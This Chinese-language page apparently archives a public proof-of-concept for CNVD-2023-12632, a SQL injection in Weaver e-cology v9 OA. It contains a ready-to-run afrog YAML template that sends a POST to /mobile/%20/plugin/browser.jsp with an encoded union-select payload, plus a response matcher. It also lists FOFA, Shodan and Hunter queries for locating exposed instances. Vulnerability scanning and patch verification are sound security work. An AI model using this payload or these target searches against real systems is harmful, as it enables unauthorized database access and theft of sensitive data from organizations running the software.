---
title: 'CNVD-2023-12632: 泛微 OA e-cology v9 sql 注入'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2023/CNVD-2023-12632.yaml
biupoc_url: https://poc.biu.life/ti/81RnbqPu98V5v1uX49eHPcbpv_srSYp81fa4NcZDf0IfK7gAj-KGQ4iAuaflpUiV3yQ-gVjGqXgIh2B4P7nvYgqwH9KgA4lPtw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-12632
- https://blog.csdn.net/Trouble_99/article/details/129639082
- https://www.sbr-info.com/fuwu/ld/628.html
- https://cn-sec.com/archives/1710341.html
- https://blog.csdn.net/qq_50854662/article/details/129661544
- https://github.com/SharpKean/CNVD-2023-12632_POC
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-cology9_SQL%E6%B3%A8%E5%85%A5-CNVD-2023-12632.md
- https://vulners.com/cnvd/CNVD-2023-12632
- https://s4e.io/tools/e-cology-v9-sql-injection-cnvd-2023-12632
- https://zhuanlan.zhihu.com/p/625931869
---

# CNVD-2023-12632: 泛微 OA e-cology v9 sql 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/81RnbqPu98V5v1uX49eHPcbpv_srSYp81fa4NcZDf0IfK7gAj-KGQ4iAuaflpUiV3yQ-gVjGqXgIh2B4P7nvYgqwH9KgA4lPtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

由于泛微e-cology9中对用户前台输入的数据未做校验，可以通过构造恶意的数据包导致SQL注入漏洞，进一步获取敏感数据。fofa: app="泛微-协同商务系统"shodan: 'ecology_JSessionid'hunter: title=="泛微-协同软件的精英团队，我们的目标：造就协同软件第一品牌！"hex(hex(hex(a' union select 1,''+(SELECT @@VERSION)+')))

## PoC

```yaml
id: CNVD-2023-12632

info:
  name: 泛微 OA e-cology v9 sql 注入
  author: zan8in
  severity: high
  verified: true
  description: |
    由于泛微e-cology9中对用户前台输入的数据未做校验，可以通过构造恶意的数据包导致SQL注入漏洞，进一步获取敏感数据。
    fofa: app="泛微-协同商务系统"
    shodan: 'ecology_JSessionid'
    hunter: title=="泛微-协同软件的精英团队，我们的目标：造就协同软件第一品牌！"
    hex(hex(hex(a' union select 1,''+(SELECT @@VERSION)+')))
  affected: 泛微e-cology V9 < 10.56
  solutions: https://www.weaver.com.cn/cs/securityDownload.asp#
  reference:
    - https://www.zhihu.com/tardis/zm/art/625931869?source_id=1003
    - https://blog.csdn.net/qq_50854662/article/details/129992329
  tags: cnvd,cnvd2023,ecology,sqli
  created: 2023/12/30

rules:
  r0:
    request:
      method: POST
      path: /mobile/%20/plugin/browser.jsp
      body: isDis=1&browserTypeId=269&keyword=%25%32%35%25%33%36%25%33%31%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%35%25%32%35%25%33%36%25%36%35%25%32%35%25%33%36%25%33%39%25%32%35%25%33%36%25%36%36%25%32%35%25%33%36%25%36%35%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%36%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%33%25%33%31%25%32%35%25%33%32%25%36%33%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%38%25%32%35%25%33%35%25%33%33%25%32%35%25%33%34%25%33%35%25%32%35%25%33%34%25%36%33%25%32%35%25%33%34%25%33%35%25%32%35%25%33%34%25%33%33%25%32%35%25%33%35%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%34%25%33%30%25%32%35%25%33%34%25%33%30%25%32%35%25%33%35%25%33%36%25%32%35%25%33%34%25%33%35%25%32%35%25%33%35%25%33%32%25%32%35%25%33%35%25%33%33%25%32%35%25%33%34%25%33%39%25%32%35%25%33%34%25%36%36%25%32%35%25%33%34%25%36%35%25%32%35%25%33%32%25%33%39%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%37
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"autoCount"') && 
      response.body.bcontains(b'"autoGet"') &&
      response.body.bcontains(b'"baseSql"') &&
      (response.body.ibcontains(b'Microsoft SQL Server') || response.body.ibcontains(b'MySQL') || response.body.ibcontains(b'Oracle'))
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2023-12632-泛微-oa-e-cology-v9-sql-注入.yaml`](../../pocs/2025/2025_cnvd-2023-12632-泛微-oa-e-cology-v9-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2023/CNVD-2023-12632.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-12632
- https://blog.csdn.net/Trouble_99/article/details/129639082
- https://www.sbr-info.com/fuwu/ld/628.html
- https://cn-sec.com/archives/1710341.html
- https://blog.csdn.net/qq_50854662/article/details/129661544
- https://github.com/SharpKean/CNVD-2023-12632_POC
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-cology9_SQL%E6%B3%A8%E5%85%A5-CNVD-2023-12632.md
- https://vulners.com/cnvd/CNVD-2023-12632
- https://s4e.io/tools/e-cology-v9-sql-injection-cnvd-2023-12632
- https://zhuanlan.zhihu.com/p/625931869
